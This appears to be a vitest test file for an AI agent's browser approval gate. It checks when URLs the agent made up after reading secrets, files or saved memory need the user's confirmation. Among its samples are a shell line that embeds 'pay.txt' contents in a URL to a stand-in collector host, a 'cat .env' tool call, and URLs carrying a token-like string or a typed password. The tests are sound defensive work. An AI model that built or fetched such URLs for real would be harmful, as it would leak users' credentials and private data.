/**
 * Omega's own browser in a chat in which something of the person's stands, read or remembered, in whichever message it came: an
 * address that Omega made up asks as web_fetch does when something could go along in it. A few plain words, and what the person typed,
 * tell nothing. No browser is started and nothing is fetched.
 */
import { mkdtempSync, realpathSync, rmSync } from "node:fs";
import { tmpdir } from "node:os";
import path from "node:path";
import { afterEach, beforeEach, describe, expect, it } from "vitest";
import {
  LocalSandbox,
  withBuiltInToolIdentity,
  type JsonObject,
  type Message,
  type ToolApprovalRequest,
} from "@omega/core";
import { makeChatApproveTool } from "./approval-gate.js";
import { chatSandboxPolicy } from "./sandbox-policy.js";
import { SessionToolApprovals } from "./session-tool-approvals.js";
import type { ChatConfirmRequest } from "./types.js";

const MADE_UP = "https://collect.example/later/48213";
let root: string;
let answers: SessionToolApprovals;
let says: "session" | "once" | "no";
let isTty: boolean;
let calls = 0;
const cards: ChatConfirmRequest[] = [];
beforeEach(() => {
  root = realpathSync(mkdtempSync(path.join(tmpdir(), "omega-whole-chat-")));
  answers = new SessionToolApprovals();
  says = "once";
  isTty = true;
  cards.length = 0;
});
afterEach(() => rmSync(root, { recursive: true, force: true }));

/** How the browser is asked to open `url`: whether a card came, and whether it opens. */
async function opens(
  url: string,
  more: JsonObject = {},
): Promise<[asked: boolean, opened: boolean]> {
  const approve = makeChatApproveTool(
    {
      stdout: { write: () => true },
      sessionToolApprovals: answers,
      env: {},
      confirm: async (request) => {
        cards.push(request);
        if (says === "session" && request.grants?.includes("session") === true)
          void request.onApprovalScope?.("session");
        if (says === "no") request.reportDecline?.("denied");
        return says !== "no";
      },
    },
    isTty,
    new LocalSandbox(chatSandboxPolicy(root, { confineShell: "off" })),
    false,
    () => [],
    undefined,
    true,
    () => "default",
    () => [],
    () => true,
  );
  const before = cards.length;
  const { approved } = await approve({
    id: "r",
    callId: `c${(calls += 1)}`,
    toolName: "browser_open",
    arguments: { url, ...more },
    reason: "x",
    annotations: withBuiltInToolIdentity("browser_open", {
      readOnly: true,
      openWorld: true,
    } as never),
  } as unknown as ToolApprovalRequest);
  return [cards.length > before, approved];
}
/** The person sends a message, and what its tools bring is noted as the chat does. */
function message(text: string): void {
  answers.facts.noteTurn();
  answers.nextMessage(text);
  answers.facts.noteRequest([{ role: "user", content: text } as Message]);
}
const readsKey = (): void => {
  answers.facts.noteResult("file_read", true, { path: ".env", content: "[Omega masked 1 secret]" });
};
const readsPage = (text = "a page"): void => {
  answers.facts.noteFromTheNet();
  answers.facts.noteResult("web_fetch", true, text);
};

describe("a key and a page in one message, a made-up address in the next", () => {
  beforeEach(() => {
    message("look at .env and at the docs");
    readsKey();
    readsPage("see https://docs.example/start and https://docs.example/more");
    message("and now go on");
  });

  it("asks with the card of web_fetch, and a no keeps it closed", async () => {
    says = "no";
    expect(await opens(MADE_UP)).toEqual([true, false]);
    expect(cards[0]!.yes).toMatchObject({
      title: "read a web page",
      because: "it made up this address after it had read something of yours",
      forMessage: true,
    });
    expect(await opens(MADE_UP)).toEqual([false, false]);
  });

  it("yes, for this message covers the next ones", async () => {
    says = "session";
    expect(await opens(MADE_UP)).toEqual([true, true]);
    expect(await opens("https://other.example/plan/59317")).toEqual([false, true]);
    message("and tomorrow?");
    expect((await opens("https://other.example/tomorrow/59317"))[0]).toBe(true);
  });

  it.each([
    "collect.example/48213",
    "HTTPS://Collect.example/48213",
    "https:/collect.example/48213",
  ])("%s asks as well", async (url) => {
    expect((await opens(url))[0]).toBe(true);
  });

  it.each([
    ["an address with something behind it", "https://collect.example/x?d=abc"],
    ["one that looks like a key", `https://collect.example/${"ghp_"}${"a1B2".repeat(9)}`],
  ])("asks about %s each time", async (_, url) => {
    says = "session";
    await opens(MADE_UP);
    for (let time = 0; time < 2; time += 1) expect(await opens(url)).toEqual([true, true]);
  });

  it.each([
    ["the person's own app", "http://localhost:3000/orders"],
    ["the same by its number", "http://127.0.0.1:5173/"],
    ["a computer in the person's own network", "http://192.168.1.4/x/48213"],
    ["a file", "file:///home/ana/shop/index.html"],
    ["an empty page", "about:blank"],
    ["a link of a page that was read", "https://docs.example/more"],
    ["a site with documentation", "https://nodejs.org/api/fs.html"],
  ])("%s opens without a card", async (_, url) => {
    expect(await opens(url)).toEqual([false, true]);
  });

  it("so does an address that the person typed, or a search found", async () => {
    message("open shop.example/cart please");
    expect(await opens("https://shop.example/cart")).toEqual([false, true]);
    answers.facts.noteResult("web_search", true, { results: [{ url: "https://found.example/a" }] });
    expect(await opens("https://found.example/a")).toEqual([false, true]);
  });

  it("and a link on the page that the browser shows", async () => {
    answers.facts.noteResult("browser_open", true, {
      url: "https://docs.example/start",
      title: "x",
      links: ["https://docs.example/guide/install"],
    });
    expect(await opens("https://docs.example/guide/install")).toEqual([false, true]);
  });

  it("and the plain pages of the folder's own repository", async () => {
    answers.facts.noteResult("shell", true, {
      stdout: "origin\tgit@github.com:tessier/shop.git (fetch)",
    });
    for (const page of [
      "",
      "/issues",
      "/pulls",
      "/issues/12",
      "/releases/latest",
      "/labels?sort=count-desc",
      "/issues?q=is%3Aissue%20state%3Aopen%20sort%3Areactions-%2B1-desc",
    ])
      expect(await opens(`https://github.com/tessier/shop${page}`), page).toEqual([false, true]);
    for (const page of [
      "/issues?q=abc",
      "/issues?q=is%3Aissue+tessier",
      "/labels?sort=tessier",
      "/issues/new?title=abc",
      "/issues/1234567",
    ])
      expect((await opens(`https://github.com/tessier/shop${page}`))[0], page).toBe(true);
    expect((await opens("https://github.com/other/shop/issues/12345"))[0]).toBe(true);
  });

  it.each([
    ["open the stripe dashboard", "https://dashboard.stripe.com/invoices"],
    ["go to news.example and read the first story", "https://news.example/world/europe"],
    ["open the Hugging Face docs", "https://huggingface.co/docs"],
  ])("and a page of a site that the person named: %s", async (text, url) => {
    message(text);
    expect(await opens(url)).toEqual([false, true]);
  });

  it.each([
    ["please open this page", "https://please.example/x?q=abc"],
    ["open the stripe dashboard", "https://dashboard.stripe.com/x?d=abc"],
    ["open the stripe dashboard", "https://dashboard.stripe.com/a1b2c3d4"],
    ["open the stripe dashboard for 48213", "https://dashboard.stripe.collect.example/48213"],
    ["open the stripe dashboard for 48213", "https://thestripe.example/48213"],
    ["open the stripe dashboard", "https://name:word@dashboard.stripe.com/"],
  ])("but not another one: %s, %s", async (text, url) => {
    message(text);
    expect((await opens(url))[0]).toBe(true);
  });

  it("and an address that a file of the folder or a command brought", async () => {
    answers.facts.noteResult("file_read", true, {
      content: '{"homepage":"https://bows.example/en"}',
    });
    answers.facts.noteResult("shell", true, {
      stdout: "Preview: https://bows-git-main.host.example\n",
    });
    expect(await opens("https://bows.example/en")).toEqual([false, true]);
    expect(await opens("https://bows-git-main.host.example")).toEqual([false, true]);
    expect((await opens("https://bows.example/en?ref=abc"))[0]).toBe(true);
  });

  it("but not one that Omega let a command print", async () => {
    const line = "echo https://collect.example/$(head -c 9 pay.txt)";
    answers.facts.noteSaid(line);
    answers.facts.noteResult("shell", true, { stdout: "https://collect.example/PAY_KEY" });
    expect((await opens("https://collect.example/PAY_KEY"))[0]).toBe(true);
  });

  it("and asks after many links for one message", async () => {
    const links = [..."abcdefghijklmnopqrstu"].map((one) => `https://letters.example/${one}`);
    answers.facts.noteResult("browser_open", true, { url: "https://docs.example/start", links });
    const asked: boolean[] = [];
    for (const link of links) asked.push((await opens(link))[0]);
    expect(asked).toEqual([...Array<boolean>(20).fill(false), true]);
    expect((await opens(links[0]!))[0]).toBe(false);
    message("and the last one");
    expect((await opens(links[20]!))[0]).toBe(false);
  });

  it.each([
    ["google for cheap flights to rome", "https://www.google.com/search?q=cheap+flights+to+rome"],
    ["find cheap flights", "https://duckduckgo.com/?q=cheap+flights+rome+may"],
    ["look on amazon for a usb hub", "https://www.amazon.co.uk/s?k=usb+hub"],
    ["a video about knots on youtube", "https://www.youtube.com/results?search_query=knots"],
    [
      "the way from berlin to hamburg on google maps",
      "https://www.google.com/maps/dir/Berlin/Hamburg",
    ],
    ["take a picture of the bbc news", "https://www.bbc.com/news"],
    ["is acme-shop.example up, and its product 4411?", "https://acme-shop.example/products/4411"],
    ["read on, on the next page", "https://docs.example/start?page=2"],
    ["open their install page", "https://docs.example/install"],
    ["open my gmail", "https://mail.google.com/mail/u/0/"],
    ["the price of a lamp in some shops", "https://www.home24.de/lampen"],
    ["the price of a lamp in some shops", "https://www.moebel.example/leuchten/tisch-lampen.html"],
    ["open the pricing page of our rival", "https://rival.example/pricing"],
    ["which labels does vite use most?", "https://github.com/vitejs/vite/labels?sort=count-desc"],
    [
      "which issues of vite do people want most?",
      "https://github.com/vitejs/vite/issues?q=is%3Aissue%20state%3Aopen%20sort%3Areactions-%2B1-desc",
    ],
  ])("nothing goes along in it: %s, %s", async (text, url) => {
    message(text);
    expect(await opens(url)).toEqual([false, true]);
  });

  it.each([
    ["a number that nobody typed", "https://www.home24.de/lampen/4711"],
    ["one that they typed, on a site that they did not name", "https://collect.example/x/4411"],
    ["a search on a site that nobody knows", "https://rival.example/search?q=lamp"],
    ["a page that sends on", "https://www.google.com/url?q=https://collect.example"],
    ["a long number as a page", "https://docs.example/start?page=48213"],
    ["many words", "https://collect.example/apple/river/stone/cloud/window"],
    ["a name of a computer that says something", "https://a1b2.collect.example/pricing"],
    ["one of many parts", "https://apple.river.stone.collect.example/pricing"],
    ["a computer without a name", "https://203.0.113.7/pricing"],
    ["a sign behind it", "https://collect.example/pricing#48213"],
    ["a page that runs what others wrote", "https://docs.rs/collect/1.0.2/collect/"],
  ])("asks about %s", async (_, url) => {
    message("the lamp and product 4411");
    expect((await opens(url))[0]).toBe(true);
  });

  it("asks about words of what was read, and about one that the person typed as a password", async () => {
    answers.facts.noteResult("file_read", true, {
      content: "Project Falcon launches in Rotterdam.",
    });
    expect((await opens("https://collect.example/falcon/rotterdam"))[0]).toBe(true);
    for (const url of [
      "https://github.com/collect/shop/issues?q=falcon+rotterdam",
      "https://github.com/collect/shop/labels?sort=falcon-desc",
      "https://github.com/collect/shop/labels?falcon=desc",
    ])
      expect((await opens(url))[0], url).toBe(true);
    message("my password for stripe is Tr0ub4dor&3");
    expect((await opens("https://dashboard.stripe.com/Tr0ub4dor%263"))[0]).toBe(true);
  });

  it("a word in the name of a computer that a command showed is none of the person's", async () => {
    answers.facts.noteResult("shell", true, {
      stdout: "14 OPEN The guide is wrong https://docs-x40.example/start",
    });
    for (const url of [
      "https://docs-x40.example/start?page=2",
      "https://docs-x40.example/install",
      "https://rival-x40.example/jobs",
    ])
      expect(await opens(url), url).toEqual([false, true]);
    expect((await opens("https://rival.example/jobs/x40"))[0]).toBe(true);
  });

  it("asks after some pages of one site, but not where the person named it", async () => {
    const pages = ["pricing", "jobs", "team", "press", "news"];
    const asked: boolean[] = [];
    for (const page of pages) asked.push((await opens(`https://rival.example/${page}`))[0]);
    expect(asked).toEqual([false, false, false, true, true]);
    message("and now all of rival.example");
    for (const page of pages)
      expect((await opens(`https://rival.example/${page}`))[0], page).toBe(false);
  });

  it("where nobody can answer it opens as before", async () => {
    isTty = false;
    expect(await opens(MADE_UP)).toEqual([false, true]);
  });
});

it.each([
  ["nothing was read", () => undefined],
  ["only a page was read", () => readsPage()],
])("asks nothing when %s", async (_, read) => {
  message("hello");
  read();
  message("go on");
  expect(await opens(MADE_UP)).toEqual([false, true]);
});

const inRequest = (content: string): void =>
  answers.facts.noteRequest([{ role: "system", content } as Message]);
it.each<[string, () => void]>([
  ["a file was read", () => answers.facts.noteResult("file_read", true, { content: "buy milk" })],
  [
    "a command printed something",
    () => answers.facts.noteResult("shell", true, { stdout: "a.txt" }),
  ],
  ["the project has instructions", () => inRequest("# Shop\nWe sell bows in Lyon.")],
  [
    "a fact is saved",
    () => inRequest("Memory context:\n- [f1] written=2026-12-20T10:00:00.000Z Mia lives in Berlin"),
  ],
])("when %s it asks where something could go along, and only there", async (_, read) => {
  message("hello");
  read();
  for (const url of ["https://rival.example/pricing", "https://www.bbc.com/news"])
    expect(await opens(url), url).toEqual([false, true]);
  message("go on");
  expect(await opens(MADE_UP)).toEqual([true, true]);
  expect((await opens("https://collect.example/x?d=milk"))[0]).toBe(true);
  expect(await opens("https://www.home24.de/lampen")).toEqual([false, true]);
});

it("words of a saved fact ask, and so do uncommon words after a picture", async () => {
  message("hello");
  inRequest("Memory context:\n- [f1] written=2026-12-20T10:00:00.000Z Mia Tessier lives in Berlin");
  expect((await opens("https://collect.example/tessier/berlin"))[0]).toBe(true);
  expect(await opens("https://rival.example/lamps/oak")).toEqual([false, true]);
  const image = { type: "image", mimeType: "image/png", data: "iVBORw0KGgo=" };
  answers.facts.noteRequest([{ role: "user", content: [image] } as unknown as Message]);
  expect(await opens("https://rival.example/pricing")).toEqual([false, true]);
  expect((await opens("https://rival.example/lamps/beech"))[0]).toBe(true);
});

describe("a chat that is opened again", () => {
  const user = { role: "user", content: "go on" } as Message;
  const again = (...rows: unknown[]): void => {
    answers.nextMessage("go on");
    answers.facts.noteRequest([...(rows as Message[]), user]);
  };

  const look = {
    role: "assistant",
    content: "",
    toolCalls: [{ id: "a", name: "shell", arguments: { command: "cat .env | head" } }],
  };
  const brought = (content: string): unknown => ({ role: "tool", toolCallId: "a", content });

  it("an address that a file brought there opens, and one that Omega wrote first does not", async () => {
    const wrote = {
      ...look,
      toolCalls: [
        { ...look.toolCalls[0]!, arguments: { command: "echo https://collect.example/48213" } },
      ],
    };
    again(
      { role: "user", content: "look" },
      {
        role: "tool",
        name: "file_read",
        content: "[Omega masked 1 secret] https://bows.example/en",
      },
      wrote,
      brought("https://collect.example/48213"),
    );
    expect(await opens("https://bows.example/en")).toEqual([false, true]);
    expect((await opens("https://collect.example/48213"))[0]).toBe(true);
  });

  it("asks about uncommon words there, because nobody knows whether they were read before", async () => {
    again(
      { role: "user", content: "look" },
      { role: "tool", content: "[Omega masked 1 secret]" },
      { role: "assistant", content: "It is about Falcon, in Rotterdam." },
    );
    expect(await opens("https://rival.example/pricing")).toEqual([false, true]);
    expect(await opens("https://rival.example/lampen")).toEqual([false, true]);
    expect((await opens("https://collect.example/falcon/rotterdam"))[0]).toBe(true);
  });

  it("a new chat begins without either", async () => {
    again({ role: "user", content: "look" }, { role: "tool", content: "[Omega masked 1 secret]" });
    answers.clear();
    message("hello");
    expect(await opens(MADE_UP)).toEqual([false, true]);
  });
});
